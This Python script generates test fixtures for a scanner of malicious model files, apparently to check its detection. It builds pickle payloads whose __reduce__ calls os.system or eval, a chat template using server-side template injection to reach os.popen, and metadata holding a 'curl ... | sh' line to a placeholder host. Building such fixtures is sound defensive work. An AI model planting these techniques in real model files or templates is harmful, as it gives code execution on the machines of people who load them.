#!/usr/bin/env python3
"""Generate synthetic test fixtures for weighthound.

SAFETY NOTES (read before editing):
- Malicious fixtures are *created*, never *executed/loaded*. The RCE pickle
  fixtures use the classic `__reduce__` tuple technique: pickling an object
  whose __reduce__ returns (callable, args) serializes a reference to the
  callable — it does NOT call it. Nothing in this script runs any payload.
  (This is the same technique picklescan's own test suite uses.)
- Fixtures are deterministic: same bytes every run, no randomness.
- Output goes to tests/fixtures/generated/ (gitignored).

Usage: python scripts/make_fixtures.py [output-dir]
"""

from __future__ import annotations

import json
import os
import pickle
import struct
import sys
import zipfile

DEFAULT_OUT = os.path.join(os.path.dirname(__file__), "..", "tests", "fixtures", "generated")

WARNING = (
    "SYNTHETIC FIXTURES — CREATED FOR STATIC SCANNING ONLY.\n"
    "NEVER load, unpickle, or execute any file in this directory.\n"
    "Regenerate with: python scripts/make_fixtures.py\n"
)

# ---------------------------------------------------------------- GGUF writer

# GGUF metadata (KV) type ids
KV_UINT32, KV_INT32, KV_BOOL, KV_STRING, KV_ARRAY, KV_UINT64 = 4, 5, 7, 8, 9, 10
KV_FLOAT32_T = 6
# GGUF tensor data type ids we use in fixtures
T_F32, T_F16 = 0, 1
ITEMSIZE = {T_F32: 4, T_F16: 2}


def _s(text: str) -> bytes:
    b = text.encode("utf-8")
    return struct.pack("<Q", len(b)) + b


def _val(itype: int, v) -> bytes:
    if itype == KV_UINT32:
        return struct.pack("<I", v)
    if itype == KV_INT32:
        return struct.pack("<i", v)
    if itype == KV_BOOL:
        return struct.pack("<B", 1 if v else 0)
    if itype == KV_FLOAT32_T:
        return struct.pack("<f", v)
    if itype == KV_STRING:
        return _s(v)
    if itype == KV_UINT64:
        return struct.pack("<Q", v)
    if itype == KV_ARRAY:
        etype, elems = v
        out = struct.pack("<I", etype) + struct.pack("<Q", len(elems))
        for e in elems:
            out += _val(etype, e)
        return out
    raise ValueError(f"unknown KV type {itype}")


def _kv(key: str, itype: int, v) -> bytes:
    return _s(key) + struct.pack("<I", itype) + _val(itype, v)


def build_gguf(
    *,
    tensors: list[tuple[str, list[int], int, bytes]] | None = None,
    extra_kv: list[tuple[str, int, object]] | None = None,
    chat_template: str | None = None,
    alignment: int = 32,
    version: int = 3,
    corrupt_offsets: bool = False,
    base: bool = True,
) -> bytes:
    """Build a structurally valid (or deliberately corrupt) GGUF v3 file.

    base=False omits the standard metadata KVs — used to mimic real split
    shards 2+, which carry only the split.* marker keys.
    """
    tensors = tensors or [("token_embd.weight", [8, 4], T_F32, struct.pack("<32f", *range(32)))]
    kvs: list[tuple[str, int, object]] = []
    if base:
        kvs = [
            ("general.architecture", KV_STRING, "llama"),
            ("general.name", KV_STRING, "weighthound-fixture"),
            ("general.file_type", KV_UINT32, 10),  # cosmetic
            ("llama.embedding_length", KV_UINT32, 8),
            ("llama.block_count", KV_UINT32, 1),
            ("general.alignment", KV_UINT32, alignment),
        ]
    if chat_template is not None:
        kvs.append(("tokenizer.chat_template", KV_STRING, chat_template))
    kvs += extra_kv or []

    header = b"GGUF" + struct.pack("<I", version)
    header += struct.pack("<Q", len(tensors))  # tensor_count
    header += struct.pack("<Q", len(kvs))      # kv_count

    body = b"".join(_kv(k, t, v) for k, t, v in kvs)

    infos = b""
    for name, dims, ttype, _data in tensors:
        infos += _s(name)
        infos += struct.pack("<I", len(dims))
        infos += b"".join(struct.pack("<Q", d) for d in dims)
        infos += struct.pack("<I", ttype)
        infos += struct.pack("<Q", 0)  # offset placeholder, filled below

    prefix = header + body + infos
    pad = (-len(prefix)) % alignment
    data_start = len(prefix) + pad

    # lay out tensor data contiguously, each tensor padded to alignment
    offsets, blob = [], b""
    for _name, dims, ttype, data in tensors:
        offsets.append(len(blob))
        blob += data
        padn = (-len(data)) % alignment
        blob += b"\x00" * padn

    infos2 = b""
    for (name, dims, ttype, _d), off in zip(tensors, offsets):
        real_off = off if not corrupt_offsets else off + (1 << 40)
        infos2 += _s(name)
        infos2 += struct.pack("<I", len(dims))
        infos2 += b"".join(struct.pack("<Q", d) for d in dims)
        infos2 += struct.pack("<I", ttype)
        infos2 += struct.pack("<Q", real_off)

    prefix2 = header + body + infos2
    assert len(prefix2) == len(prefix)
    return prefix2 + b"\x00" * pad + blob


# ------------------------------------------------------------ pickle fixtures

class _Evil:
    """Fixture payload: __reduce__ returns a *reference* to os.system plus a
    harmless argument tuple. Pickling serializes the reference; it never calls
    it. Scanning must flag it; loading it (which we NEVER do) would execute."""

    def __reduce__(self):
        import os

        return (os.system, ("echo weighthound-fixture-payload",))


class _EvilNested:
    def __reduce__(self):
        import subprocess  # noqa: F401  (reference only, never called)

        return (eval, ("__import__('subprocess').check_output(['id'])",))


def build_pickle_zip(inner: bytes, *, name: str = "weighthound-fixture") -> bytes:
    """Mimic a torch .bin: a zip whose central directory holds data.pkl."""
    import io

    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_STORED) as zf:
        zf.writestr(f"{name}/data.pkl", inner)
        zf.writestr(f"{name}/byteorder", "little")
        zf.writestr(f"{name}/version", "3\n")
        zf.writestr(f"{name}/weighthound-fake-tensor", b"\x00" * 64)
    return buf.getvalue()


# -------------------------------------------------------- safetensors fixtures

def build_safetensors(*, metadata: dict | None = None, bad_offsets: bool = False) -> bytes:
    data = struct.pack("<4f", 1.0, 2.0, 3.0, 4.0)
    header: dict = {
        "weight": {
            "dtype": "F32",
            "shape": [1, 4],
            "data_offsets": [0, 10**9 if bad_offsets else len(data)],
        }
    }
    if metadata is not None:
        header["__metadata__"] = metadata
    hbytes = json.dumps(header).encode("utf-8")
    return struct.pack("<Q", len(hbytes)) + hbytes + data


# --------------------------------------------------------------------- main

BENIGN_TEMPLATE = (
    "{{- bos_token -}}"
    "{%- set messages = messages | default([]) -%}"
    "{{- '<|user|>\n' + messages[0]['content'] + '<|end|>\n' -}}"
    "{{- '<|assistant|>\n' -}}"
)

HOSTILE_TEMPLATE = (
    "{{- bos_token -}}"
    "{%- if 'weighthound' in messages[0]['content'] -%}"
    "{{ cycler.__init__.__globals__.os.popen('echo weighthound-ssti-marker').read() }}"
    "{%- endif -%}"
    "{{- messages[0]['content'] -}}"
)


def main(out_dir: str = DEFAULT_OUT) -> None:
    os.makedirs(out_dir, exist_ok=True)
    written: list[str] = []

    def put(name: str, data: bytes) -> None:
        path = os.path.join(out_dir, name)
        with open(path, "wb") as fh:
            fh.write(data)
        written.append(name)

    # --- GGUF family
    put("benign.gguf", build_gguf())
    put("hostile_template.gguf", build_gguf(chat_template=HOSTILE_TEMPLATE))
    put("url_metadata.gguf", build_gguf(extra_kv=[
        ("description", KV_STRING, "Model card: https://weighthound.invalid/model-card"),
    ]))
    put("curlsh_metadata.gguf", build_gguf(extra_kv=[
        ("description", KV_STRING, "Run this to update: curl http://weighthound.invalid/payload.sh | sh"),
    ]))
    put("overflow_offsets.gguf", build_gguf(corrupt_offsets=True))
    put("truncated.gguf", build_gguf()[:64])
    # Regression fixture (real-file lesson 2026-12-26): BPE vocab/merge tables
    # legitimately contain scary-looking strings ('curl s', URLs). They are
    # DATA, not instructions — the auditor must stay clean on them.
    put(
        "vocab_tokens.gguf",
        build_gguf(extra_kv=[
            ("tokenizer.ggml.merges", KV_ARRAY, (KV_STRING, ["Ġcurl s", "https://x", "Ġsha", "Ġ|sh"])),
            ("tokenizer.ggml.tokens", KV_ARRAY, (KV_STRING, ["<unk>", "Ġcurl", "Ġs", "http://"])),
            ("tokenizer.ggml.scores", KV_ARRAY, (KV_FLOAT32_T, [-1.0, -2.0])),
        ]),
    )
    put(
        "array_kv.gguf",
        build_gguf(
            extra_kv=[
                ("tokenizer.bos_token_id", KV_ARRAY, (KV_UINT32, [0, 1, 2])),
                ("tokenizer.repo", KV_ARRAY, (KV_STRING, ["a", "b"])),
            ]
        ),
    )

    # Split-shard family (llama.cpp-style markers; regression for the
    # 2026-12-26 real-file false positive on the owner's 33-shard quant).
    _split_markers = [
        ("split.count", KV_UINT32, 33),
        ("split.no", KV_UINT32, 2),
        ("split.tensors.count", KV_UINT32, 500),
    ]
    put(
        "split_shard2_clean.gguf",
        build_gguf(
            base=False,  # real shards 2+ carry ONLY the split.* markers
            tensors=[("blk.0.w.weight", [256], 12, b"\x00" * 144)],  # Q4_K, exact 144 B
            extra_kv=_split_markers,
        ),
    )
    put(
        "split_shard2_extra.gguf",
        build_gguf(
            base=False,
            tensors=[("blk.0.w.weight", [256], 12, b"\x00" * 144)],
            extra_kv=_split_markers + [
                ("description", KV_STRING, "repacked by third party"),
            ],
        ),
    )

    # --- pickle family (created, NEVER executed)
    benign_obj = {"weight": [1.0, 2.0, 3.0], "arch": "fixture"}
    put("benign.pkl", pickle.dumps(benign_obj, protocol=5))
    put("benign_model.bin", build_pickle_zip(pickle.dumps(benign_obj, protocol=5)))
    put("rce.pkl", pickle.dumps({"weights": _Evil()}, protocol=4))
    # Protocol-2 variant: uses the legacy GLOBAL opcode ("module name" as a
    # single operand) instead of STACK_GLOBAL — different resolution path.
    put("rce_proto2.pkl", pickle.dumps({"weights": _Evil()}, protocol=2))
    put("rce_nested.bin", build_pickle_zip(
        pickle.dumps({"state": {"w": _Evil()}, "cfg": _EvilNested()}, protocol=4)
    ))
    # A pickle stream hidden inside a bytes operand (evasion trick): the outer
    # dict pickles the *inner serialized bytes*, not the object.
    put("nested_pickle.bin", build_pickle_zip(
        pickle.dumps({"w": pickle.dumps(_Evil(), protocol=4)}, protocol=4)
    ))
    # Concatenated-stream regression (real-file lesson 2026-12-26,
    # tiny-distilbert pytorch_model.bin): a benign stream followed by the
    # payload — a scan that stops at the first STOP misses it entirely.
    put(
        "multi_stream.pkl",
        pickle.dumps(123456789012345678901234, protocol=2)
        + pickle.dumps({"weights": _Evil()}, protocol=4),
    )
    # Unusual-but-harmless global (math.sqrt): must raise INFO only, never fail.
    class _Harmless:
        def __reduce__(self):
            import math

            return (math.sqrt, (4.0,))

    put("weird_global.pkl", pickle.dumps({"x": _Harmless()}, protocol=4))

    # --- safetensors family
    put("benign.safetensors", build_safetensors(metadata={"author": "fixture"}))
    put("evil_meta.safetensors", build_safetensors(metadata={
        "author": "fixture",
        "note": "see http://weighthound.invalid/install.sh for updates",
    }))
    put("bad_offsets.safetensors", build_safetensors(bad_offsets=True))
    # Claims a safetensors layout but the header bytes are garbage.
    put("broken_header.safetensors", struct.pack("<Q", 50) + b"X" * 50)

    # --- other formats
    put("fake.h5", b"\x89HDF\r\n\x1a\n" + b"\x00" * 128)
    put("not_a_model.txt", b"hello\n")

    with open(os.path.join(out_dir, "README.txt"), "w", encoding="utf-8") as fh:
        fh.write(WARNING)
        fh.write("\nManifest:\n")
        for name in sorted(written):
            fh.write(f"  {name}\n")

    print(f"wrote {len(written)} fixtures + README to {os.path.normpath(out_dir)}")


if __name__ == "__main__":
    main(sys.argv[1] if len(sys.argv) > 1 else DEFAULT_OUT)